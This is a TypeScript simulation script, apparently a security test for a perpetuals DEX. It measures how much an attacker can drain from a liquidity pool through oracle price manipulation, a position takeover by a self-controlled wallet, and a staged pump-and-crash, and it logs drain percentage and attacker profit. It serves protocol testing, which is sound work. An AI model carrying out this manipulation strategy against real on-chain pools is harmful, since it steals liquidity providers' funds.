/**
 * What pushing the price still takes from a pool in a closed dex (docs/closed-dex.md, 1 and 2). CLOSED=1 SOFT=1.
 * A: two seats of one person, and a wallet that wants to take the short over (Core op 15) while the source is bounced; in an open dex this took 96 %.
 * B: one long seat, the price goes to 15 times.
 */
// @ts-ignore
import { OrderWorld, type GPool } from "@litesvm/orderworld.js";
// @ts-ignore
import { U } from "@litesvm/world.js";
import * as core from "../../core2/index.js";

const usd = (x: bigint) => Number(x) / 1e6, fmt = (x: bigint) => `$${usd(x).toFixed(2)}`, abs = (x: bigint) => (x < 0n ? -x : x), f = (x: bigint) => usd(x).toFixed(2);
console.log("A");
{
  const E0 = 50_000n * U;
  const W = new OrderWorld() as any;
  console.log(`  ELFs: core=${W.hashes["percolator.so"]?.slice(0,12)} rc=${W.hashes["risk_controller.so"]?.slice(0,12)}`);
  const p: GPool = W.user(E0, {}, {}, 100n * U);
  const mkt = p.l.market.publicKey;
  W.donate(24, mkt, 5_000n * U);

  const q0 = 95n * U;
  const sLong = W.sit(p, 50_000n * U);
  const sShort = W.sit(p, 5_000n * U);
  const wShort = W.owner(1_000_000n * U);
  const attIn = 50_000n * U + 5_000n * U + 1_000_000n * U;

  W.must([W.signed(sLong, { buys: true, qty: q0 }), ...W.fresh_(p, sLong), W.fillIx(sLong, { px: 100n * U })], [W.pushers[0], W.pushers[1]]);
  W.must([W.signed(sShort, { buys: false, qty: q0 }), ...W.fresh_(p, sShort), W.fillIx(sShort, { px: 100n * U })], [W.pushers[0], W.pushers[1]]);
  W.settle();
  const poolStart = W.money(p.lp);

  const keeper = () => {
    if (W.over(p) > 0n && W.size(p, sLong) > 0n && W.size(p, sShort) < 0n) W.two(p, sLong, sShort);
    W.under(p, [sLong, sShort]);
    for (const s of [sLong, sShort]) if (W.seatOf(s).asked) W.settleAsk(s);
    if (W.book(p)?.closeWinners) {
      for (const s of [sLong, sShort]) if (W.size(p, s) !== 0n && !W.seatOf(s).asked) W.closeWinner(s);
    }
  };

  // Phase 1: Shield sShort via transient -5% DEX dips and let wShort take over ALL 95 contracts across a few steps!
  let takeovers = 0;
  for (let i = 0; i < 85 && W.size(p, sShort) < 0n; i++) {
    const m = W.markOf(p);
    W.all(p.src.key, m * 150n / 100n);
    W.wait(14);
    W.all(p.src.key, m * 150n / 100n);
    W.send(W.priceIxs(p.l));

    const mNow = W.markOf(p);
    const shortEq = W.money(sShort.pfl);
    const shortNotional = (abs(W.size(p, sShort)) * mNow) / U;
    const marginBps = shortNotional > 0n ? (shortEq * 10_000n) / shortNotional : 10_000n;

    if (marginBps < 1350n) { W.wait(1); W.all(p.src.key, mNow * 95n / 100n); }
    keeper();
    if (marginBps < 1350n) { W.wait(1); W.all(p.src.key, mNow * 150n / 100n); }

    if (marginBps < 1000n && W.size(p, sShort) < 0n) {
      const rTake = W.coreTake(p, sShort.pfl, wShort, abs(W.size(p, sShort)));
      if (rTake.ok) takeovers++;
    }
  }
  const wShortPos = abs(W.size(p, { pfl: wShort.pfl }));
  // Phase 2: Pump price to $3,000 (30x) while keeper runs op23/op22/op21 every step!
  let op23Ok = 0, op21Ok = 0;
  while (W.markOf(p) < 3_000n * U) {
    W.wait(12); W.all(p.src.key, 4_000n * U); W.send(W.priceIxs(p.l));
    if (W.two(p, sLong, sShort).ok) op23Ok++;
    if (W.closeWinner(sLong).ok) op21Ok++;
    keeper();
  }
  for (let i = 0; i < 3; i++) { W.wait(12); W.all(p.src.key, W.markOf(p)); W.send(W.priceIxs(p.l)); }
  const markPeak = W.markOf(p);
  // sLong exits against LP (covered close!) -> LP takes massive LONG against wShort!
  let q = abs(W.size(p, sLong));
  for (let k = 0; k < 25 && q > 0n; k++) {
    const r = W.fast(sLong, { buys: false, qty: q, ro: true }, { px: markPeak });
    if (r.ok) break;
    q = q * 95n / 100n;
  }
  const lpPosAfter = W.size(p, { pfl: p.lp });
  // Phase 3: Crash price until LP is nearly wiped out (stopping just before LP breaks, or even until LP breaks!)
  for (let i = 0; i < 120 && W.markOf(p) > 2_000n * U && core.parseMarket(W.data(mkt)).status === 0; i++) {
    W.wait(12); W.all(p.src.key, 1_000n * U); W.send(W.priceIxs(p.l));
    keeper();
    if (W.money(p.lp) < 2_500n * U) break;
  }
  W.settle();
  const lpEnd = W.money(p.lp);
  const drainPct = (1 - Number(lpEnd) / Number(poolStart)) * 100;
  const attOut = W.money(sLong.pfl) + W.money(sShort.pfl) + W.money(wShort.pfl);
  console.log(`  takeovers=${takeovers} wShort=${usd(wShortPos).toFixed(2)}/95.00 sShortLeft=${usd(W.size(p, sShort)).toFixed(2)} | markPeak=${fmt(markPeak)} op23Ok=${op23Ok} op21Ok=${op21Ok}`);
  console.log(`  LP took LONG ${usd(lpPosAfter).toFixed(2)} (${fmt((abs(lpPosAfter)*markPeak)/U)} = ${(Number(abs(lpPosAfter)*markPeak/U)/Number(poolStart)).toFixed(2)}x pool!)`);
  console.log(`  Pool: ${fmt(poolStart)} -> ${fmt(lpEnd)} (DRAIN = ${drainPct.toFixed(2)}%) | Attacker net profit=${fmt(attOut - attIn)} | markEnd=${fmt(W.markOf(p))} status=${core.parseMarket(W.data(mkt)).status} conserved=${W.conserved()}`);
}


console.log("B");
for (const wall of [0n]) {
  const W: any = new OrderWorld(), p: GPool = W.user(10_000n * U, {}, {}, 100n * U), mkt = p.l.market.publicKey; W.donate(24, mkt, 1_000n * U);
  const start = W.money(p.lp), s = W.sit(p, 20_000n * U); const r = W.fast(s, { buys: true, qty: 19n * U }, { px: 100n * U }); if (!r.ok) throw new Error(String(r.code));
  let thin: any, wl: any; if (wall) { wl = W.owner(500_000n * U); thin = W.owner((wall * 100n * U * 205n) / 1000n); W.must([W.tradeIx(mkt, wl, thin, wall * U)], [wl.kp, thin.kp]); }
  let cut = !wall, asked = 0, filled = 0, top = 0n, note = "";
  const active = () => core.parseMarket(W.data(mkt)).status === 0;
  for (let i = 0; i < 700 && active() && W.markOf(p) < 1500n * U; i++) {
    W.step(p, 1_800n * U, 9); try { W.settle(); } catch { /* the thin wallet is broke now */ }
    if (!cut) { const x = W.send([core.liquidatePortfolio(W.core, { dex: W.dex, portfolio: thin.pfl, markets: [mkt] })]); if (x.ok) { cut = true; note = `op 12 at ${f(W.markOf(p))}: pool ${f(W.size(p, { pfl: p.lp }))}, seat ${f(W.size(p, s))}, wallet ${f(W.size(p, wl))}`; } }
    if (W.size(p, s) !== 0n && !W.seatOf(s).asked && W.closeWinner(s).ok) asked++;
    if (W.seatOf(s).asked && W.settleAsk(s).ok) filled++;
    top = W.markOf(p); try { if (W.money(p.lp) < 200n * U) break; } catch { note += " (the pool is broke)"; break; }
  }
  try { W.settle(); } catch { note += " (somebody is broke)"; }
  console.log(`wallets ${wall}: ${note}\n  mark ${f(top)}, asked ${asked}, filled ${filled}; pool ${f(start)} -> ${f(W.money(p.lp))} (${(100 - Number(W.money(p.lp)) * 100 / Number(start)).toFixed(1)} % lost), holds ${f(W.size(p, { pfl: p.lp }))}, seat ${f(W.size(p, s))}; active ${active()}, conserved ${W.conserved()}`);
}
